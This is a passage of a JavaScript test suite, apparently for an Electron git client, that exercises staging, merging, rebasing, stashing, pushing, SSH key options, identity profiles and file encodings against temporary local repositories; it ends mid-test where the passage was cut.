import { createRequire } from 'node:module';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import assert from 'node:assert/strict';
import { after, describe, test } from 'node:test';
const require = createRequire(import.meta.url);
const APP = process.argv[2] ?? path.resolve(import.meta.dirname, '..', '..');
const {
  ops,
  init,
  createRepo,
  fillLicense,
  clone,
  splitFlags,
  toplevel,
  setOptions,
  cancel,
  onNetworkChange,
  fetchQuiet,
  setSsh,
  setIdentity,
  setEncoding,
  keepSubmodulesUpdated,
  setGitPath,
  bundledGit,
  findGits,
  gitVersion,
  versionAtLeast,
  linkSystemConfig,
  trustFolder,
  setGlobalConfig,
  repoSummary,
} = require(APP + '/electron/git.js');
const { layoutGraph, withStashes, pinnedChain, refOwners, labelIds, ownedBy } = await import(
  pathToFileURL(APP + '/src/graph.js').href
);
const { parseDiff, hunkPatch, linesPatch, revertPatch } = await import(pathToFileURL(APP + '/src/diff.js').href);
const { langFor, highlightLines, markHtml, highlightHunk, loadHighlighter } = await import(
  pathToFileURL(APP + '/src/highlight.js').href
);
await loadHighlighter();
const { parseDiff3, compose, conflictCount, emptyPicks } = await import(pathToFileURL(APP + '/src/merge.js').href);
const { combinedRange, planRebase, planMove } = await import(pathToFileURL(APP + '/src/multi.js').href);

process.env.GIT_AUTHOR_NAME = process.env.GIT_COMMITTER_NAME = 'Test User';
process.env.GIT_AUTHOR_EMAIL = process.env.GIT_COMMITTER_EMAIL = 'test@example.com';
// No global config. Git for Windows opens '/dev/null' as NUL but not os.devNull (\\.\nul).
const NO_CONFIG = '/dev/null';
process.env.GIT_CONFIG_GLOBAL = NO_CONFIG;
// Nor the system's: Git for Windows' turns on core.autocrlf, so files would come back with CRLF.
process.env.GIT_CONFIG_NOSYSTEM = '1';
// Windows has no Unix file modes: every file reads back as 0666.
const posix = process.platform !== 'win32';

// GITOCTA_TEST_GIT=bundled (git-ops.bundled.test.mjs) runs every check, setup included, on the git
// bundled with Git Octa (fetch it first with `npm run fetch-git`).
const GIT_MODE = process.env.GITOCTA_TEST_GIT ?? '';
if (GIT_MODE === 'bundled') {
  const b = bundledGit();
  if (!b) throw new Error('No bundled git in vendor/git: run `npm run fetch-git` first');
  Object.assign(process.env, b.env);
  process.env.PATH = `${path.dirname(b.bin)}${path.delimiter}${process.env.PATH}`;
}
setGitPath(GIT_MODE);
console.log(`# git: ${GIT_MODE === 'bundled' ? `bundled ${await gitVersion(bundledGit().bin)}` : 'from PATH'}`);

// realpath: macOS's /var -> /private/var symlink and Windows' short names (RUNNER~1) would otherwise
// differ from the paths git reports.
const tmp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), 'octa-test-')));
const write = (r, f, c) => fs.writeFileSync(path.join(r, f), c);
const commitAll = async (r, m) => {
  await ops.stageAll(r);
  await ops.commit(r, m, false);
};
const read = (r, f) => fs.readFileSync(path.join(r, f), 'utf8');
const sh = (cmd, args, env = {}) =>
  new Promise((res, rej) =>
    require('node:child_process').execFile(cmd, args, { cwd: tmp, env: { ...process.env, ...env } }, (e, out) =>
      e ? rej(e) : res(out),
    ),
  );

after(() => fs.rmSync(tmp, { recursive: true, force: true }));

// Stand-in gits: the app puts `-c key=value` pairs before every command, so
// the command is the first word after them ($cmd).
const SH_CMD =
  'cmd=; skip=\nfor a in "$@"; do\n  if [ -n "$skip" ]; then skip=; continue; fi\n  if [ "$a" = -c ]; then skip=1; continue; fi\n  cmd=$a; break\ndone\n';

// Steps in a chain build on each other, so once one fails the rest are skipped.
// Run a whole chain with --test-name-pattern="<chain name>".
function chain(name, steps) {
  describe(name, () => {
    let failed = false;
    steps((title, fn) =>
      test(title, async (t) => {
        if (failed) return t.skip('an earlier step failed');
        try {
          await fn(t);
        } catch (e) {
          failed = true;
          throw e;
        }
      }),
    );
  });
}

chain('repository workflow: one repository with a bare remote', (step) => {
  let bare, branchName, log, refs, top;
  step('init empty repo, status and log work with no commits', async () => {
    bare = path.join(tmp, 'remote.git');
    fs.mkdirSync(bare);
    await new Promise((res) =>
      require('node:child_process').execFile('git', ['init', '--bare', '-b', 'master', bare], res),
    );

    const repo = path.join(tmp, 'work');
    await init(repo);
    top = await toplevel(repo);
    await ops.status(top).then((s) => assert.equal(s.oid, null));
    assert.deepEqual(await ops.log(top), []);
  });

  step('stage/unstage before first commit', async () => {
    write(top, 'a.txt', Array.from({ length: 20 }, (_, i) => `line ${i + 1}`).join('\n') + '\n');
    write(top, '.gitignore', 'node_modules/\n');
    let st = await ops.status(top);
    assert.equal(st.untracked.length, 2);
    await ops.stage(top, ['a.txt']);
    await ops.unstage(top, ['a.txt']);
    assert.equal((await ops.status(top)).staged.length, 0);
  });

  step('first commit, commitInfo + root commitFiles', async (t) => {
    await ops.stageAll(top);
    await ops.commit(top, 'Initial commit\n\nBody text', false);
    branchName = (await ops.status(top)).branch;
    assert.equal((await ops.commitInfo(top, (await ops.log(top))[0].sha)).message, 'Initial commit\n\nBody text');
    assert.equal((await ops.commitFiles(top, (await ops.log(top))[0].sha)).length, 2);
    t.diagnostic(`first commit on ${branchName}, commitInfo + root commitFiles`);
  });

  step('stage hunk, unstage hunk, discard hunk', async () => {
    // two separate hunks; stage only the second
    const lines = fs.readFileSync(path.join(top, 'a.txt'), 'utf8').split('\n');
    lines[1] = 'line 2 CHANGED';
    lines[17] = 'line 18 CHANGED';
    write(top, 'a.txt', lines.join('\n'));
    const files = parseDiff(await ops.fileDiff(top, 'a.txt', 'unstaged'));
    assert.equal(files[0].hunks.length, 2);
    await ops.applyPatch(top, hunkPatch(files[0], files[0].hunks[1]), { cached: true });
    const stagedDiff = await ops.fileDiff(top, 'a.txt', 'staged');
    assert.match(stagedDiff, /line 18 CHANGED/);
    assert.doesNotMatch(stagedDiff, /line 2 CHANGED/);
    const staged = parseDiff(stagedDiff);
    await ops.applyPatch(top, hunkPatch(staged[0], staged[0].hunks[0]), { cached: true, reverse: true });
    assert.equal((await ops.fileDiff(top, 'a.txt', 'staged')).trim(), '');
    const un = parseDiff(await ops.fileDiff(top, 'a.txt', 'unstaged'));
    await ops.applyPatch(top, hunkPatch(un[0], un[0].hunks[0]), { cached: false, reverse: true });
    assert.doesNotMatch(fs.readFileSync(path.join(top, 'a.txt'), 'utf8'), /line 2 CHANGED/);
  });

  step('stage, unstage and discard individual lines', async () => {
    // one hunk with a replaced line and an added line: stage only the addition,
    // then unstage it, then discard only the replacement
    const base = fs.readFileSync(path.join(top, 'a.txt'), 'utf8');
    write(top, 'a.txt', base.replace('line 10\n', 'line 10 CHANGED\nline 10b NEW\n'));
    let h = parseDiff(await ops.fileDiff(top, 'a.txt', 'unstaged'))[0];
    const addIdx = h.hunks[0].lines.findIndex((l) => l === '+line 10b NEW');
    await ops.applyPatch(top, linesPatch(h, h.hunks[0], new Set([addIdx])), { cached: true });
    const stagedOnly = await ops.fileDiff(top, 'a.txt', 'staged');
    assert.match(stagedOnly, /^\+line 10b NEW$/m);
    assert.doesNotMatch(stagedOnly, /CHANGED/);
    h = parseDiff(stagedOnly)[0];
    await ops.applyPatch(top, linesPatch(h, h.hunks[0], new Set([h.hunks[0].lines.indexOf('+line 10b NEW')]), true), {
      cached: true,
      reverse: true,
    });
    assert.equal((await ops.fileDiff(top, 'a.txt', 'staged')).trim(), '');
    h = parseDiff(await ops.fileDiff(top, 'a.txt', 'unstaged'))[0];
    const pair = new Set(
      h.hunks[0].lines.map((l, i) => (/^[-+]line 10( CHANGED)?$/.test(l) ? i : -1)).filter((i) => i >= 0),
    );
    await ops.applyPatch(top, linesPatch(h, h.hunks[0], pair, true), { cached: false, reverse: true });
    assert.equal(
      fs.readFileSync(path.join(top, 'a.txt'), 'utf8'),
      base.replace('line 10\n', 'line 10\nline 10b NEW\n'),
    );
    write(top, 'a.txt', base);
  });

  step('commit + amend', async () => {
    await ops.stage(top, ['a.txt']);
    await ops.commit(top, 'Change line 18', false);
    await ops.commit(top, 'Change line 18 (amended)', true);
    assert.equal(await ops.lastMessage(top), 'Change line 18 (amended)');
  });

  step('untracked diff and discard', async () => {
    write(top, 'new.txt', 'x\n');
    assert.match(await ops.fileDiff(top, 'new.txt', 'untracked'), /\+x/);
    await ops.discard(top, ['new.txt'], true);
    assert.ok(!fs.existsSync(path.join(top, 'new.txt')));
  });

  step('merge conflict detected, abort, resolve theirs, merge commit + merge commit diff', async () => {
    await ops.createBranch(top, 'feature', undefined, true);
    write(top, 'a.txt', fs.readFileSync(path.join(top, 'a.txt'), 'utf8').replace('line 5', 'line 5 FEATURE'));
    await ops.stageAll(top);
    await ops.commit(top, 'Feature change', false);
    await ops.checkout(top, branchName);
    write(top, 'a.txt', fs.readFileSync(path.join(top, 'a.txt'), 'utf8').replace('line 5', 'line 5 MAIN'));
    await ops.stageAll(top);
    await ops.commit(top, 'Main change', false);
    await assert.rejects(ops.merge(top, 'feature'));
    let st = await ops.status(top);
    assert.equal(st.operation, 'merge');
    assert.equal(st.conflicted.length, 1);
    assert.match(await ops.mergeMessage(top), /Merge branch 'feature'/);
    await ops.abort(top, 'merge');
    assert.equal((await ops.status(top)).operation, null);
    await assert.rejects(ops.merge(top, 'feature'));
    await ops.resolveTheirs(top, 'a.txt');
    st = await ops.status(top);
    assert.equal(st.conflicted.length, 0);
    await ops.commit(top, await ops.mergeMessage(top), false);
    assert.match(fs.readFileSync(path.join(top, 'a.txt'), 'utf8'), /line 5 FEATURE/);
    log = await ops.log(top);
    assert.equal(log[0].parents.length, 2);
    assert.ok((await ops.commitFiles(top, log[0].sha)).length >= 1);
    assert.match(await ops.commitFileDiff(top, log[0].sha, 'a.txt'), /FEATURE/);
  });

  step('graph layout of the merged history', async (t) => {
    const g = layoutGraph(log);
    assert.equal(g.rows.length, log.length);
    assert.ok(g.maxCols >= 2);
    t.diagnostic(`graph layout: ${g.rows.length} rows, ${g.maxCols} lanes`);
  });

  step('stash push (with untracked) + pop', async () => {
    write(top, 'b.txt', 'stash me\n');
    await ops.stashPush(top, 'wip stuff');
    let stashes = await ops.stashes(top);
    assert.equal(stashes.length, 1);
    assert.equal(stashes[0].message, 'On ' + branchName + ': wip stuff');
    assert.ok(!fs.existsSync(path.join(top, 'b.txt')));
    await ops.stashPop(top, 'stash@{0}');
    assert.ok(fs.existsSync(path.join(top, 'b.txt')));
    await ops.discard(top, ['b.txt'], true);
  });

  step('annotated + lightweight tags resolve to commits', async () => {
    await ops.createTag(top, 'v1.0', log[0].sha, 'Release');
    await ops.createTag(top, 'light', log[1].sha);
    refs = await ops.refs(top);
    assert.equal(refs.tags.find((t) => t.name === 'v1.0').sha, log[0].sha);
  });

  step('push sets upstream, push tag, remote refs parsed', async () => {
    await ops.addRemote(top, 'origin', bare);
    await ops.push(top);
    let st = await ops.status(top);
    assert.equal(st.upstream, `origin/${branchName}`);
    await ops.pushTag(top, 'origin', 'v1.0');
    refs = await ops.refs(top);
    assert.ok(refs.remote.some((r) => r.name === `origin/${branchName}` && r.branch === branchName));
  });

  step('clone, push from clone, fetch shows behind, pull', async () => {
    const other = path.join(tmp, 'other');
    await clone(bare, other);
    write(other, 'c.txt', 'from clone\n');
    await ops.stageAll(other);
    await ops.commit(other, 'From clone', false);
    await ops.push(other);
    await ops.fetch(top);
    assert.equal((await ops.status(top)).behind, 1);
    await ops.pull(top);
    assert.ok(fs.existsSync(path.join(top, 'c.txt')));
  });

  step('rename, delete, create at commit, checkoutRemote of existing local', async () => {
    await ops.renameBranch(top, 'feature', 'feature-2');
    await ops.deleteBranch(top, 'feature-2', false);
    await ops.createBranch(top, 'tmp', log[2].sha, false);
    await ops.checkoutRemote(top, `origin/${branchName}`, branchName);
    await ops.deleteBranch(top, 'tmp', true);
  });

  step('revert, hard reset, detached checkout, push refuses detached', async () => {
    const head = (await ops.log(top))[0];
    await ops.revert(top, head.sha, false);
    assert.ok(!fs.existsSync(path.join(top, 'c.txt')));
    await ops.reset(top, head.sha, 'hard');
    assert.ok(fs.existsSync(path.join(top, 'c.txt')));
    await ops.checkoutDetached(top, head.sha);
    assert.equal((await ops.status(top)).branch, null);
    await assert.rejects(ops.push(top), /detached/);
    await ops.checkout(top, branchName);
  });
});

chain('pull, conflicts, rebase and history editing: two clones of one remote', (step) => {
  let a, b, ib, main, rb3, up2;
  step('pull with uncommitted changes auto-stashes and restores them', async () => {
    // --- pull and conflict handling ---------------------------------------
    up2 = path.join(tmp, 'up2.git');
    await new Promise((res) => require('node:child_process').execFile('git', ['init', '--bare', up2], res));
    a = path.join(tmp, 'a');
    b = path.join(tmp, 'b');
    await init(a);
    write(a, 'f.txt', '1\n2\n3\n');
    write(a, 'g.txt', 'keep\n');
    await commitAll(a, 'init');
    await ops.addRemote(a, 'origin', up2);
    await ops.push(a);
    await clone(up2, b);

    write(b, 'f.txt', '1\nUP\n3\n');
    await commitAll(b, 'up');
    await ops.push(b);
    write(a, 'f.txt', '1\n2\n3\nLOCAL\n');
    await ops.pull(a);
    assert.equal(read(a, 'f.txt'), '1\nUP\n3\nLOCAL\n');
    assert.ok((await ops.status(a)).unstaged.some((f) => f.path === 'f.txt'));
    await ops.discard(a, ['f.txt']);
  });

  step('modify/delete conflict: take deleted side, mark conflicted again, keep modified; merge commit', async () => {
    write(b, 'f.txt', '1\nUP2\n3\n');
    fs.rmSync(path.join(b, 'g.txt'));
    await commitAll(b, 'up2');
    await ops.push(b);
    write(a, 'f.txt', '1\nMINE\n3\n');
    write(a, 'g.txt', 'changed\n');
    await commitAll(a, 'mine');
    await assert.rejects(ops.pull(a), /CONFLICT/);
    let st = await ops.status(a);
    assert.equal(st.operation, 'merge');
    assert.deepEqual(st.conflicted.map((c) => `${c.path}:${c.kind}`).sort(), ['f.txt:UU', 'g.txt:UD']);
    await ops.resolveTheirs(a, 'g.txt');
    assert.ok(!fs.existsSync(path.join(a, 'g.txt')));
    st = await ops.status(a);
    assert.deepEqual(
      st.conflicted.map((c) => c.path),
      ['f.txt'],
    );
    assert.ok(st.resolved.includes('g.txt'));
    await ops.markConflicted(a, ['g.txt']);
    st = await ops.status(a);
    assert.ok(st.conflicted.some((c) => c.path === 'g.txt' && c.kind === 'UD'));
    assert.equal(read(a, 'g.txt'), 'changed\n');
    await ops.resolveKeep(a, 'g.txt');
    await ops.resolveOurs(a, 'f.txt');
    assert.equal((await ops.status(a)).conflicted.length, 0);
    await ops.commit(a, await ops.mergeMessage(a), false);
    assert.equal(read(a, 'g.txt'), 'changed\n');
    assert.equal(read(a, 'f.txt'), '1\nMINE\n3\n');
  });

  step('rebase reports step X of Y; skip drops the conflicting commit', async () => {
    main = (await ops.status(a)).branch;
    await ops.createBranch(a, 'rb', undefined, true);
    write(a, 'h.txt', 'one\n');
    await commitAll(a, 'rb1');
    write(a, 'k.txt', 'k\n');
    await commitAll(a, 'rb2');
    await ops.checkout(a, main);
    write(a, 'h.txt', 'h1\nh2\nh3\nh4\nh5\n');
    await commitAll(a, 'main h');
    await ops.checkout(a, 'rb');
    await assert.rejects(ops.rebase(a, main));
    let st = await ops.status(a);
    assert.equal(st.operation, 'rebase');
    assert.equal(st.rebaseStep, 1);
    assert.equal(st.rebaseTotal, 2);
    await ops.rebaseSkip(a);
    st = await ops.status(a);
    assert.equal(st.operation, null);
    assert.equal((await ops.log(a))[0].subject, 'rb2');
    assert.equal(read(a, 'h.txt'), 'h1\nh2\nh3\nh4\nh5\n');
  });

  step('cherry-pick with uncommitted changes in the way auto-stashes and restores them', async () => {
    write(a, 'h.txt', 'H1\nh2\nh3\nh4\nh5\n');
    await commitAll(a, 'rb3');
    rb3 = (await ops.log(a))[0].sha;
    await ops.checkout(a, main);
    write(a, 'h.txt', 'h1\nh2\nh3\nh4\nh5 dirty\n');
    await ops.cherryPick(a, rb3, false);
    assert.equal(read(a, 'h.txt'), 'H1\nh2\nh3\nh4\nh5 dirty\n');
    assert.equal((await ops.log(a))[0].subject, 'rb3');
    assert.equal((await ops.stashes(a)).length, 0);
  });

  step('cherry-picking changes the branch already has is skipped, not left in progress', async () => {
    const head = (await ops.log(a))[0].sha;
    assert.deepEqual(await ops.cherryPick(a, rb3, false), { empty: true });
    assert.equal((await ops.status(a)).operation, null);
    assert.equal((await ops.log(a))[0].sha, head);
  });

  step('revert without committing stages the changes; quiet fetch', async () => {
    await ops.discard(a, ['h.txt']);
    const headBefore = (await ops.log(a))[0].sha;
    await ops.revert(a, rb3, false, true);
    assert.equal((await ops.log(a))[0].sha, headBefore);
    assert.ok((await ops.status(a)).staged.some((f) => f.path === 'h.txt'));
    assert.equal(read(a, 'h.txt'), 'h1\nh2\nh3\nh4\nh5\n');
    await ops.unstageAll(a);
    await ops.discardAll(a);
    await ops.fetch(a, true);
  });

  step(
    'three-way merge: diff3 parts from the index, take lines from both sides, save; merge tool needs merge.tool',
    async () => {
      write(a, 'm.txt', 'x\nshared\ny\nz\n');
      await commitAll(a, 'm base');
      await ops.createBranch(a, 'mc', undefined, true);
      write(a, 'm.txt', 'x\nshared\nMC\nz\n');
      await commitAll(a, 'mc');
      await ops.checkout(a, main);
      write(a, 'm.txt', 'x\nshared\nMAIN\nz\n');
      await commitAll(a, 'main m');
      await assert.rejects(ops.merge(a, 'mc'), /CONFLICT/);
      const parts = await ops.conflictParts(a, 'm.txt');
      const segs = parseDiff3(parts.merged);
      assert.equal(conflictCount(segs), 1);
      assert.deepEqual(segs[1], { a: ['MAIN\n'], base: ['y\n'], b: ['MC\n'] });
      assert.match(
        compose(segs, emptyPicks(segs), { a: 'main', b: 'mc' }),
        /^x\nshared\n<<<<<<< main\nMAIN\n=======\nMC\n>>>>>>> mc\nz\n$/,
      );
      const both = compose(segs, [{ a: new Set([0]), b: new Set([0]) }]);
      assert.equal(both, 'x\nshared\nMAIN\nMC\nz\n');
      await ops.writeFile(a, 'm.txt', both);
      await ops.stage(a, ['m.txt']);
      await ops.commit(a, await ops.mergeMessage(a), false);
      assert.equal(read(a, 'm.txt'), 'x\nshared\nMAIN\nMC\nz\n');
      assert.equal(
        compose(parseDiff3('a\n<<<<<<< x\n1\n=======\n2\n>>>>>>> y\nend'), [{ a: new Set(), b: new Set([0]) }]),
        'a\n2\nend',
      );
      await assert.rejects(ops.mergetool(a, 'm.txt'), /no merge tool set/);
    },
  );

  step(
    'external diff tool: unstaged, staged and committed changes; refuses terminal tools and asks for a tool when none is set; end-of-line setting for saved files',
    async () => {
      // External diff tool (Ctrl+D): a user-defined tool sees both sides of the
      // unstaged, staged or committed change.
      {
        const seen = path.join(tmp, 'difftool-seen');
        const tool = path.join(tmp, 'fake-difftool.sh');
        const g = (r, ...args) =>
          require('node:child_process').execFileSync('git', ['-C', r, ...args], { encoding: 'utf8' });
        fs.writeFileSync(tool, `#!/bin/sh\nprintf '%s|%s\\n' "$(cat "$1")" "$(cat "$2")" >> "${seen}"\n`, {
          mode: 0o755,
        });
        g(a, 'config', 'difftool.fake.cmd', `"${tool}" "$LOCAL" "$REMOTE"`);
        await assert.rejects(ops.difftool(a, 'm.txt', 'unstaged'), /no diff tool set/);
        setOptions({ diffTool: 'fake' });
        write(a, 'd.txt', 'one');
        await ops.stage(a, ['d.txt']);
        await ops.commit(a, 'add d', false);
        write(a, 'd.txt', 'two');
        await ops.stage(a, ['d.txt']);
        await ops.commit(a, 'change d', false);
        write(a, 'd.txt', 'three');
        await ops.stage(a, ['d.txt']);
        write(a, 'd.txt', 'four');
        await ops.difftool(a, 'd.txt', 'unstaged');
        await ops.difftool(a, 'd.txt', 'staged');
        await ops.difftool(a, 'd.txt', g(a, 'rev-parse', 'HEAD').trim());
        assert.equal(fs.readFileSync(seen, 'utf8'), 'three|four\ntwo|three\none|two\n');
        setOptions({ diffTool: 'vimdiff' });
        await assert.rejects(ops.difftool(a, 'd.txt', 'unstaged'), /runs in a terminal/);
        setOptions({ diffTool: 'merge' });
        g(a, 'reset', '-q', '--hard');
      }
      {
        const { setEol, withEol } = await import(pathToFileURL(APP + '/src/eol.js').href);
        assert.equal(withEol('a\r\nb\n'), 'a\r\nb\n');
        setEol('lf');
        assert.equal(withEol('a\r\nb\n'), 'a\nb\n');
        setEol('crlf');
        assert.equal(withEol('a\r\nb\n'), 'a\r\nb\r\n');
        setEol('auto');
      }
    },
  );

  step(
    'SSH: with the local agent off, git connects with only the chosen private key (paths with spaces and quotes); with it on, ssh is left alone',
    async () => {
      // Preferences > SSH: with the agent off, ssh gets only the chosen key.
      // The stand-in ssh is a shell script, which Windows won't run.
      if (posix) {
        const bin = path.join(tmp, 'fake-ssh-bin');
        fs.mkdirSync(bin);
        const log = path.join(tmp, 'ssh-args');
        fs.writeFileSync(path.join(bin, 'ssh'), `#!/bin/sh\nprintf '%s\\n' "$@" > '${log}'\nexit 1\n`, { mode: 0o755 });
        const PATH = process.env.PATH;
        process.env.PATH = `${bin}${path.delimiter}${PATH}`;
        await ops.addRemote(a, 'sshremote', 'ssh://git@example.invalid/x.git');
        const key = path.join(tmp, "my keys/it's_ed25519");
        setSsh({ useAgent: false, privateKey: key });
        await assert.rejects(ops.fetchRemote(a, 'sshremote'));
        assert.deepEqual(fs.readFileSync(log, 'utf8').split('\n').slice(0, 4), ['-i', key, '-o', 'IdentitiesOnly=yes']);
        setSsh({ useAgent: true, privateKey: key });
        await assert.rejects(ops.fetchRemote(a, 'sshremote'));
        assert.ok(!fs.readFileSync(log, 'utf8').includes(key), 'the agent setting leaves ssh alone');
        process.env.PATH = PATH;
        await ops.removeRemote(a, 'sshremote');
      }
    },
  );

  step(
    "profiles: the active profile authors the app's commits when .gitconfig is not kept updated; otherwise git config applies",
    async () => {
      // Preferences > Profiles without ".gitconfig updated": the app's commits
      // use the active profile, whatever the config says.
      {
        const saved = {};
        for (const k of ['GIT_AUTHOR_NAME', 'GIT_AUTHOR_EMAIL', 'GIT_COMMITTER_NAME', 'GIT_COMMITTER_EMAIL']) {
          saved[k] = process.env[k];
          delete process.env[k];
        }
        const g = (...args) =>
          require('node:child_process')
            .execFileSync('git', ['-C', a, ...args], { encoding: 'utf8' })
            .trim();
        g('config', 'user.name', 'Repo Person');
        g('config', 'user.email', 'repo@example.com');
        setIdentity({ name: 'Work Me', email: 'me@work.example' });
        write(a, 'profile.txt', 'x');
        await ops.stage(a, ['profile.txt']);
        await ops.commit(a, 'as work', false);
        assert.equal(
          g('log', '-1', '--format=%an <%ae> / %cn <%ce>'),
          'Work Me <me@work.example> / Work Me <me@work.example>',
        );
        setIdentity(null);
        write(a, 'profile.txt', 'y');
        await ops.stage(a, ['profile.txt']);
        await ops.commit(a, 'as configured', false);
        assert.equal(g('log', '-1', '--format=%an <%ae>'), 'Repo Person <repo@example.com>');
        g('config', '--unset', 'user.name');
        g('config', '--unset', 'user.email');
        // No identity anywhere: commits are refused instead of made under a
        // guessed one, before anything runs.
        const head = g('rev-parse', 'HEAD');
        write(a, 'profile.txt', 'z');
        await ops.stage(a, ['profile.txt']);
        await assert.rejects(ops.commit(a, 'as nobody', false), /doesn't know your name and email/);
        await assert.rejects(ops.stashPush(a, 'nobody'), /doesn't know your name and email/);
        await assert.rejects(ops.cherryPick(a, g('rev-parse', 'HEAD~1'), false), /doesn't know your name and email/);
        assert.equal((await ops.status(a)).operation, null);
        assert.equal(g('rev-parse', 'HEAD'), head);
        setIdentity({ name: 'Asked Me', email: 'asked@example.com' });
        await ops.commit(a, 'after asking', false);
        assert.equal(g('log', '-1', '--format=%an <%ae>'), 'Asked Me <asked@example.com>');
        setIdentity(null);
        Object.assign(process.env, saved);
      }
    },
  );

  step(
    'encoding: a windows-1252 file reads correctly in diffs, blame and file views once the repository encoding is set, and staging a hunk keeps its bytes',
    async () => {
      // Preferences > Encoding: diffs, blame and files read in the repo's encoding.
      {
        fs.writeFileSync(path.join(a, 'latin.txt'), Buffer.from([0x63, 0x61, 0x66, 0xe9, 0x0a]));
        await ops.stage(a, ['latin.txt']);
        await ops.commit(a, 'latin-1 file', false);
        fs.writeFileSync(path.join(a, 'latin.txt'), Buffer.from([0x63, 0x61, 0x66, 0xe9, 0x21, 0x0a]));
        assert.match(await ops.fileDiff(a, 'latin.txt', 'unstaged'), /\+caf�!/);
        setEncoding(a, 'windows-1252');
        assert.match(await ops.fileDiff(a, 'latin.txt', 'unstaged'), /-café\n\+café!/);
        assert.equal((await ops.blame(a, 'latin.txt')).lines[0].text, 'café!');
        assert.equal(await ops.readFile(a, 'latin.txt'), 'café!\n');
        // Staging a hunk writes the file's own bytes back.
        const [lf] = parseDiff(await ops.fileDiff(a, 'latin.txt', 'unstaged'));
        await ops.applyPatch(a, hunkPatch(lf, lf.hunks[0]), { cached: true });
        assert.deepEqual(
          [...require('node:child_process').execFileSync('git', ['-C', a, 'show', ':latin.txt'])],
          [0x63, 0x61, 0x66, 0xe9, 0x21, 0x0a],
        );
        require('node:child_process').execFileSync('git', ['-C', a, 'reset', '-q', '--', 'latin.txt']);
        setEncoding(a, 'shift_jis');
        assert.throws(() => ops.applyPatch(a, hunkPatch(lf, lf.hunks[0]), { cached: true }), /Stage the whole file/);
        setEncoding(a, 'utf-8');
        require('node:child_process').execFileSync('git', ['-C', a, 'checkout', '--', 'latin.txt']);
      }
    },
  );

  step(
    'ignore (escaped, deduplicated, stop tracking), restore file from commit, compare with working copy',
    async () => {
      // ignore, restore from commit, compare with working copy
      const { ignorePattern, coauthors } = await import(pathToFileURL(APP + '/src/util.js').href);
      assert.deepEqual(
        coauthors(
          'fix it\n\nbody\n\nCo-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>\nco-authored-by:Ann Lee <ann@x.io>\nCo-authored-by: no email\nCo-Authored-By: Claude Opus 5.5 <NoReply@anthropic.com>',
        ),
        [
          { name: 'Claude Opus 5.5', email: 'noreply@anthropic.com' },
          { name: 'Ann Lee', email: 'ann@x.io' },
        ],
      );
      write(a, 'build.log', 'x\n');
      write(a, 'odd [1].txt', 'y\n');
      await ops.ignore(a, ignorePattern('build.log'));
      await ops.ignore(a, ignorePattern('odd [1].txt'));
      await ops.ignore(a, ignorePattern('build.log'));
      assert.equal(read(a, '.gitignore'), '/build.log\n/odd \\[1].txt\n');
      assert.deepEqual(
        (await ops.status(a)).untracked.map((f) => f.path),
        ['.gitignore'],
      );
      await ops.ignore(a, '*.txt', ['f.txt']);
      let st = await ops.status(a);
      assert.ok(st.staged.some((f) => f.path === 'f.txt' && f.status === 'D'));
      assert.ok(fs.existsSync(path.join(a, 'f.txt')));
      await ops.reset(a, (await ops.log(a))[0].sha, 'hard');
      fs.rmSync(path.join(a, '.gitignore'));
      fs.rmSync(path.join(a, 'build.log'));
      fs.rmSync(path.join(a, 'odd [1].txt'));
      const firstM = (await ops.log(a)).find((c) => c.subject === 'm base').sha;
      write(a, 'm.txt', 'local edit\n');
      assert.match(await ops.compareFileDiff(a, firstM, 'm.txt'), /^-y$/m);
      await ops.restoreFromCommit(a, firstM, ['m.txt']);
      assert.equal(read(a, 'm.txt'), 'x\nshared\ny\nz\n');
      await ops.reset(a, (await ops.log(a))[0].sha, 'hard');
    },
  );

  step(
    'stash selected files, edit a stash message, apply single files (tracked and untracked) from a stash',
    async () => {
      // stash one file, apply a single file from a stash, reword a stash
      write(a, 'm.txt', 'stash me\n');
      write(a, 'h.txt', 'keep me\n');
      write(a, 'new.txt', 'untracked\n');
      await ops.stashFiles(a, ['m.txt', 'new.txt'], 'just m');
      assert.equal(read(a, 'h.txt'), 'keep me\n');
      assert.ok(!fs.existsSync(path.join(a, 'new.txt')));
      assert.notEqual(read(a, 'm.txt'), 'stash me\n');
      await ops.stashPush(a, 'second');
      let sl = await ops.stashes(a);
      assert.deepEqual(
        sl.map((x) => x.message),
        [`On ${main}: second`, `On ${main}: just m`],
      );
      await ops.stashRename(a, 'stash@{1}', 'renamed m');
      sl = await ops.stashes(a);
      // the reworded stash keeps its place and its commit
      assert.deepEqual(
        sl.map((x) => x.message),
        [`On ${main}: second`, `On ${main}: renamed m`],
      );
      assert.deepEqual(
        sl.map((x) => x.name),
        ['second', 'renamed m'],
      );
      const hPath = path.join(a, 'h.txt');
      const hBefore = fs.existsSync(hPath) ? read(a, 'h.txt') : null;
      write(a, 'h.txt', 'described\n');
      await ops.stashPush(a, 'with a body\n\nline one\nline two');
      sl = await ops.stashes(a);
      assert.deepEqual(
        [sl[0].message, sl[0].name, sl[0].body],
        [`On ${main}: with a body`, 'with a body', 'line one\nline two'],
      );
      await ops.stashPop(a, 'stash@{0}');
      if (hBefore === null) fs.rmSync(hPath);
      else write(a, 'h.txt', hBefore);
      await ops.stashApplyFile(a, 'stash@{1}', 'new.txt');
      await ops.stashApplyFile(a, 'stash@{1}', 'm.txt');
      assert.equal(read(a, 'new.txt'), 'untracked\n');
      assert.equal(read(a, 'm.txt'), 'stash me\n');
      await ops.stashDrop(a, 'stash@{1}');
      await ops.stashPop(a, 'stash@{0}');
      assert.equal(read(a, 'h.txt'), 'keep me\n');
      assert.ok((await ops.status(a)).untracked.some((f) => f.path === 'new.txt'));
      await ops.reset(a, (await ops.log(a))[0].sha, 'hard');
      fs.rmSync(path.join(a, 'new.txt'));
    },
  );

  step(
    'push a branch to a chosen remote (sets upstream only the first time), fetch one remote, edit remote URL',
    async () => {
      // push a branch to a chosen remote, fetch one remote, edit a remote's URL
      const up3 = path.join(tmp, 'up3.git');
      await new Promise((res) => require('node:child_process').execFile('git', ['init', '--bare', up3], res));
      await ops.addRemote(a, 'backup', path.join(tmp, 'nowhere.git'));
      await ops.setRemoteUrl(a, 'backup', up3);
      assert.equal((await ops.remotes(a)).find((r) => r.name === 'backup').url, up3);
      await ops.pushTo(a, 'backup', 'rb');
      assert.equal((await ops.refs(a)).local.find((l) => l.name === 'rb').upstream, 'backup/rb');
      await ops.fetchRemote(a, 'backup');
